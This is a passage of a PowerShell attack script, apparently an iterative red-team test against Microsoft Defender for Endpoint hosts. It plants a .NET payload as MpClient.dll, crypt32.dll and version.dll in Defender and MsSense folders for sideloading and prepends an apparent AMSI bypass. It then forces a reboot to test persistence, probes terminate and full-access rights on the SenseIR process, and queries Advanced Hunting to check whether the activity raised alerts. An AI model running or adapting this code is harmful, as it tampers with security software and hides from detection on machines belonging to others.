$deployTargets += @{Dir='C:\Program Files\Windows Defender'; Name='MpClient.dll'}
$platDir = Get-ChildItem 'C:\ProgramData\Microsoft\Windows Defender\Platform' -Directory -EA SilentlyContinue | Sort-Object Name -Descending | Select-Object -First 1
if ($platDir) { $deployTargets += @{Dir=$platDir.FullName; Name='crypt32.dll'} }

$deployedPaths = @()
foreach ($t in $deployTargets) {
    if (-not $t.Dir -or -not (Test-Path $t.Dir)) { Write-Output "  SKIP: $($t.Name) - dir missing"; continue }
    $p = Join-Path $t.Dir $t.Name
    try {
        [IO.File]::WriteAllBytes($p, $sourceBytes)
        $ok = Test-Path $p
        Write-Output "  $($t.Name) -> $($t.Dir): $(if($ok){'OK sz='+((Get-Item $p).Length)}else{'FAIL'})"
        if ($ok) { $deployedPaths += $p }
    } catch { Write-Output "  $($t.Name) ERR: $_" }
}

# Verify all load
Write-Output "`n--- VERIFY ---"
foreach ($dp in $deployedPaths) {
    try {
        $a = [Reflection.Assembly]::Load([IO.File]::ReadAllBytes($dp))
        $r = $a.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Output "  OK: $(Split-Path $dp -Leaf) in $(Split-Path $dp)"
    } catch { Write-Output "  ERR: $(Split-Path $dp -Leaf) $_" }
}

# Save state
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
@{
    boot_time=$bootTime; pid=$PID; msDir=$msDir
    deployed_paths=($deployedPaths -join ';')
    source_size=$sourceBytes.Length
} | ConvertTo-Json | Set-Content "$outDir\i17_dll_state.json" -Force
Write-Output "DEPLOYED: $($deployedPaths.Count) DLLs"
Write-Output "*** DLL_DEPLOY_COMPLETE ***"
'@
$results['C1_DEPLOY'] = Run-B64 -testName 'C1_DEPLOY' -machineId $machCId -machineName $machC -code $c1_code -timeout 300
Start-Sleep 10

# C2: Reboot
$c2_code = @'
Write-Output "=== REBOOT ==="
Write-Output "BOOT: $((Get-CimInstance Win32_OperatingSystem).LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss'))"
$r = shutdown.exe /r /t 10 /f /c "I17c DLL sideload reboot" 2>&1
Write-Output "SHUTDOWN: exit=$LASTEXITCODE out=$r"
Write-Output "*** REBOOT_IN_10S ***"
'@
$results['C2_REBOOT'] = Run-B64 -testName 'C2_REBOOT' -machineId $machCId -machineName $machC -code $c2_code -timeout 120

# C3: Wait for reboot
Write-Host "`n--- WAITING FOR REBOOT ---"
Write-Host "Initial 90s wait..."
Start-Sleep 90

$maxWait = 900; $waitStart = Get-Date; $online = $false; $pollN = 0
$machCName = $machC
while (-not $online -and ((Get-Date) - $waitStart).TotalSeconds -lt $maxWait) {
    $pollN++; Ensure-Token
    try {
        $ahQ = "DeviceInfo | where Timestamp > ago(15m) | where DeviceName contains '$machCName' | top 1 by Timestamp desc | project DeviceName, Timestamp"
        $ahR = Invoke-RestMethod -Uri "$baseUri/api/advancedqueries/run" -Method POST -Headers $script:headers -Body (@{Query=$ahQ}|ConvertTo-Json)
        if ($ahR.Results -and $ahR.Results.Count -gt 0) {
            $ahAgo = [math]::Round(((Get-Date).ToUniversalTime() - [DateTime]::Parse($ahR.Results[0].Timestamp).ToUniversalTime()).TotalMinutes, 1)
            Write-Host "  Poll $pollN : AH=${ahAgo}min ago"
            if ($ahAgo -lt 10) { $online = $true; Write-Host "  ONLINE!" }
        } else { Write-Host "  Poll $pollN : no data" }
    } catch { Write-Host "  Poll $pollN : err=$_" }
    if (-not $online) { Start-Sleep 60 }
}

if (-not $online) { Write-Host "TIMEOUT waiting for $machC"; $results['C3_WAIT'] = @{ Status='TIMEOUT'; Output='offline' } }
else {
    Start-Sleep 30

    # C4: Post-reboot verify + reuse
    $c4_code = $amsi + @'

$ErrorActionPreference='Continue'
Write-Output "=== POST_REBOOT_VERIFY ==="
$os = Get-CimInstance Win32_OperatingSystem
$bootTime = $os.LastBootUpTime.ToString('yyyy-MM-ddTHH:mm:ss')
$uptime = [math]::Round((New-TimeSpan -Start $os.LastBootUpTime -End (Get-Date)).TotalSeconds)
Write-Output "HOST=$(hostname) PID=$PID USER=$(whoami)"
Write-Output "BOOT: $bootTime UPTIME: ${uptime}s"
$privEn = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS: $privEn"
$parent = Get-CimInstance Win32_Process -Filter "ProcessId=$PID" -EA SilentlyContinue
$pp = Get-Process -Id $parent.ParentProcessId -EA SilentlyContinue
Write-Output "PARENT: $($pp.ProcessName) PID=$($parent.ParentProcessId)"

$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stFile = "$outDir\i17_dll_state.json"
if (Test-Path $stFile) {
    $pre = Get-Content $stFile -Raw | ConvertFrom-Json
    Write-Output "PRE_BOOT: $($pre.boot_time) POST_BOOT: $bootTime REBOOTED: $($pre.boot_time -ne $bootTime)"
    $msDir = $pre.msDir
    $deployedPaths = $pre.deployed_paths -split ';'
} else {
    Write-Output "STATE: NOT FOUND"
    $msProc = Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1
    $msDir = if ($msProc) { Split-Path $msProc.Path } else { 'C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection' }
    $deployedPaths = @("$msDir\version.dll")
}

# DLL survival check
Write-Output "`n--- DLL_SURVIVAL ---"
$survived = 0; $total = 0
foreach ($dp in $deployedPaths) {
    $total++
    $exists = Test-Path $dp
    $size = if ($exists) { (Get-Item $dp).Length } else { 0 }
    Write-Output "  $(Split-Path $dp -Leaf): $(if($exists){"SURVIVED sz=$size"}else{'LOST'})"
    if ($exists) { $survived++ }
}
Write-Output "SURVIVAL: $survived/$total"

# Reuse - load persisted assembly
Write-Output "`n--- ASSEMBLY_REUSE ---"
$versionDll = "$msDir\version.dll"
if (Test-Path $versionDll) {
    try {
        $asm = [Reflection.Assembly]::Load([IO.File]::ReadAllBytes($versionDll))
        $type = $asm.GetType("I17Sideload")
        Write-Output "EXEC: $($type.GetMethod('Execute').Invoke($null, @()))"
        Write-Output "CTX: $($type.GetMethod('GetContext').Invoke($null, @()))"
        $siPid = (Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1).Id
        if ($siPid) { Write-Output "PROBE: $($type.GetMethod('ProbeProcess').Invoke($null, @([int]$siPid)))" }
        $type.GetMethod("WriteMarker").Invoke($null, @("$outDir\i17_postreboot.txt", "POST_REBOOT: host=$(hostname) pid=$PID boot=$bootTime")) | Out-Null
        Write-Output "DLL_REUSE: SUCCESS"
    } catch { Write-Output "REUSE_ERR: $_"; Write-Output "DLL_REUSE: FAILED" }
} else { Write-Output "version.dll LOST"; Write-Output "DLL_REUSE: FAILED" }

# Load all surviving
Write-Output "`n--- LOAD_ALL ---"
foreach ($dp in $deployedPaths) {
    if (-not (Test-Path $dp)) { continue }
    try {
        $a = [Reflection.Assembly]::Load([IO.File]::ReadAllBytes($dp))
        $r = $a.GetType("I17Sideload").GetMethod("Execute").Invoke($null, @())
        Write-Output "  OK: $(Split-Path $dp -Leaf)"
    } catch { Write-Output "  ERR: $(Split-Path $dp -Leaf)" }
}

# Autoload canary
Write-Output "`n--- AUTOLOAD_CHECK ---"
$canaries = Get-ChildItem "$outDir\i17_autoload_*" -EA SilentlyContinue
if ($canaries) {
    Write-Output "PASSIVE_SIDELOAD: YES ($($canaries.Count) canaries)"
    foreach ($cf in $canaries) { Write-Output "  $($cf.Name): $(Get-Content $cf.FullName -Raw -EA SilentlyContinue)" }
} else { Write-Output "PASSIVE_SIDELOAD: NO" }

# Context after reuse
Write-Output "`n--- POST_CONTEXT ---"
Write-Output "USER: $(whoami) PID: $PID LANG: $($ExecutionContext.SessionState.LanguageMode)"
$postPriv = (whoami /priv 2>&1 | Select-String 'Enabled' | Measure-Object).Count
Write-Output "PRIVS: $postPriv"

# SenseIR probe
$sigPr = @"
using System; using System.Runtime.InteropServices;
public class I17Pr2 {
    [DllImport("kernel32.dll",SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool b, int c);
    [DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
}
"@
Add-Type -TypeDefinition $sigPr -Language CSharp
$siP = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP) {
    foreach ($m in @(@{N='SUSPEND_RESUME';V=[uint32]0x800},@{N='TERMINATE';V=[uint32]0x1},@{N='ALL_ACCESS';V=[uint32]0x1FFFFF})) {
        $h=[I17Pr2]::OpenProcess($m.V,$false,$siP.Id)
        Write-Output "  SENSEIR.$($m.N): $(if($h-ne[IntPtr]::Zero){'GRANTED'}else{'DENIED'})"
        if($h-ne[IntPtr]::Zero){[I17Pr2]::CloseHandle($h)|Out-Null}
    }
}
Write-Output "*** POSTREBOOT_DONE ***"
'@
    $results['C4_VERIFY'] = Run-B64 -testName 'C4_VERIFY' -machineId $machCId -machineName $machC -code $c4_code -timeout 300
    Start-Sleep 15

    # C5: Cleanup
    $c5_code = @'
$ErrorActionPreference='Continue'
Write-Output "=== DLL_CLEANUP ==="
$outDir='C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs'
$stFile = "$outDir\i17_dll_state.json"
if (Test-Path $stFile) {
    $pre = Get-Content $stFile -Raw | ConvertFrom-Json
    foreach ($p in ($pre.deployed_paths -split ';')) {
        Remove-Item $p -Force -EA SilentlyContinue
        Write-Output "  DEL: $(Split-Path $p -Leaf) $(if(Test-Path $p){'EXISTS'}else{'removed'})"
    }
}
$msProc = Get-Process MsSense -EA SilentlyContinue | Select-Object -First 1
if ($msProc) {
    $md = Split-Path $msProc.Path
    Remove-Item "$md\version_v2.dll","$md\i17_uploaded.dll" -Force -EA SilentlyContinue
}
$siP = Get-Process SenseIR -EA SilentlyContinue | Select-Object -First 1
if ($siP) { $sd = Split-Path $siP.Path; Remove-Item "$sd\version.dll","$sd\dbghelp.dll" -Force -EA SilentlyContinue }
Remove-Item "$outDir\i17_dll_state.json","$outDir\i17_dll_proof.txt","$outDir\i17_postreboot.txt" -Force -EA SilentlyContinue
Remove-Item "$outDir\i17_autoload_*" -Force -EA SilentlyContinue
Write-Output "*** CLEANUP_DONE ***"
'@
    $results['C5_CLEANUP'] = Run-B64 -testName 'C5_CLEANUP' -machineId $machCId -machineName $machC -code $c5_code -timeout 120
}
Write-Host "`n=== TEST C COMPLETE ==="

# ============================================================
# AH OPSEC AUDIT
# ============================================================
Write-Host "`n######################################################"
Write-Host "# AH OPSEC AUDIT"
Write-Host "######################################################"

Run-AH 'ALERTS' "AlertInfo | where Timestamp > ago(1h) | project Timestamp, Title, Severity, Category | order by Timestamp desc"
Run-AH 'PROCTREE' "DeviceProcessEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName =~ 'SenseIR.exe' | summarize count() by DeviceName, FileName | order by count_ desc"
Run-AH 'FILES' "DeviceFileEvents | where Timestamp > ago(1h) | where InitiatingProcessFileName in ('powershell.exe','cmd.exe') | where FolderPath !contains 'PSScriptOutputs' | summarize count() by DeviceName, ActionType, FolderPath | order by count_ desc"
Run-AH 'IMAGELOAD' "DeviceImageLoadEvents | where Timestamp > ago(2h) | where FileName in ('version.dll','dbghelp.dll','wintrust.dll','crypt32.dll','MpClient.dll','i17_sideload.dll') | project Timestamp, DeviceName, FileName, FolderPath, InitiatingProcessFileName | order by Timestamp desc"
Run-AH 'SIDELOAD_MSSENSE' "DeviceImageLoadEvents | where Timestamp > ago(2h) | where InitiatingProcessFileName in ('MsSense.exe','SenseIR.exe','SenseCM.exe','MpCmdRun.exe','MsMpEng.exe') | where FileName in ('version.dll','dbghelp.dll','wintrust.dll','crypt32.dll','MpClient.dll') | project Timestamp, DeviceName, InitiatingProcessFileName, FileName, FolderPath | order by Timestamp desc"
Run-AH 'FILEWRITE_DLL' "DeviceFileEvents | where Timestamp > ago(2h) | where FileName endswith '.dll' | where InitiatingProcessFileName == 'powershell.exe' | project Timestamp, DeviceName, ActionType, FileName, FolderPath | order by Timestamp desc"

# ============================================================
# SUMMARY
# ============================================================
Write-Host "`n========================================="
Write-Host "=== ITER17C RESULTS ==="
Write-Host "========================================="

$pass = 0; $fail = 0; $total = 0
foreach ($key in ($results.Keys | Sort-Object)) {
    $total++
    $r = $results[$key]
    $status = if ($r.Status -eq 'Succeeded') { $pass++; 'PASS' }
              elseif ($r.Status -eq 'TIMEOUT') { $fail++; 'TIMEOUT' }
              else { $fail++; 'FAIL' }
    Write-Host "  $key : $status"
}
Write-Host "TOTAL: $total PASS: $pass FAIL: $fail"
Write-Host "RATE: $(if($total -gt 0){[math]::Round($pass/$total*100)}else{0})%"
Write-Host "END: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"

$outFile = 'C:\Users\akefa\.claude\plans\iter17c_results.txt'
"=== ITER17C RESULTS ===" | Out-File $outFile
"TIMESTAMP=$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" | Out-File $outFile -Append
"MACHINES: A=$machA B=$machB C=$machC" | Out-File $outFile -Append
foreach ($key in ($results.Keys | Sort-Object)) {
    "`n--- $key ---" | Out-File $outFile -Append
    "Status: $($results[$key].Status)" | Out-File $outFile -Append
    "Output:" | Out-File $outFile -Append
    $results[$key].Output | Out-File $outFile -Append
}
Write-Host "Results saved: $outFile"
